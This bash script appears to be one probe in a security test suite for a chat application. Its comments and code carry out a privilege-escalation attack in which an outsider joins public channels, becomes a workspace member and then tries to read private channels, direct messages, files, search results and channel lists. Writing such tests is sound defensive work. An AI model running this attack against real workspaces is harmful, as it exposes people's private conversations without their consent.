#!/usr/bin/env bash
# Attack: a normal workspace member reads private channels and other people's DMs.
#
# Joining a public channel of an open workspace is allowed for everyone and
# makes the outsider a workspace member. Some apps then check only "is the
# caller in this workspace" where they should check "is the caller in this
# channel". After the legitimate join, the outsider reads through every route
# (messages, pins, thread replies, search, files, WebSocket replay) without
# joining the private channels, and looks at the workspace's channel list for
# private topics.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
pub=$( { for s in $(workspace_slugs "$t"); do api "$t" GET "/api/workspaces/$s"; done; } | python3 -c '
import sys, json
for line in sys.stdin:
    try: d = json.loads(line)
    except Exception: continue
    for c in d.get("channels") or []:
        if isinstance(c, dict) and not c.get("is_private") and not c.get("is_dm"): print(c.get("id"))')
# If the workspace list is hidden from strangers, the public channels are not
# known by name, so the outsider simply asks to join each channel id.
[ -z "$pub" ] && pub=$(channel_ids "$t")
for c in $pub; do api "$t" POST "/api/channels/$c/join" >/dev/null; done   # the allowed step
forget                                                                     # look again as a member
{ sweep_all "$t"
  for s in $(workspace_slugs "$t"); do
    api "$t" GET "/api/workspaces/$s?include_archived=1&include_private=1"
    api "$t" GET "/api/workspaces/$s/channels"
    api "$t" GET "/api/workspaces/$s/groups"
  done
} | flags
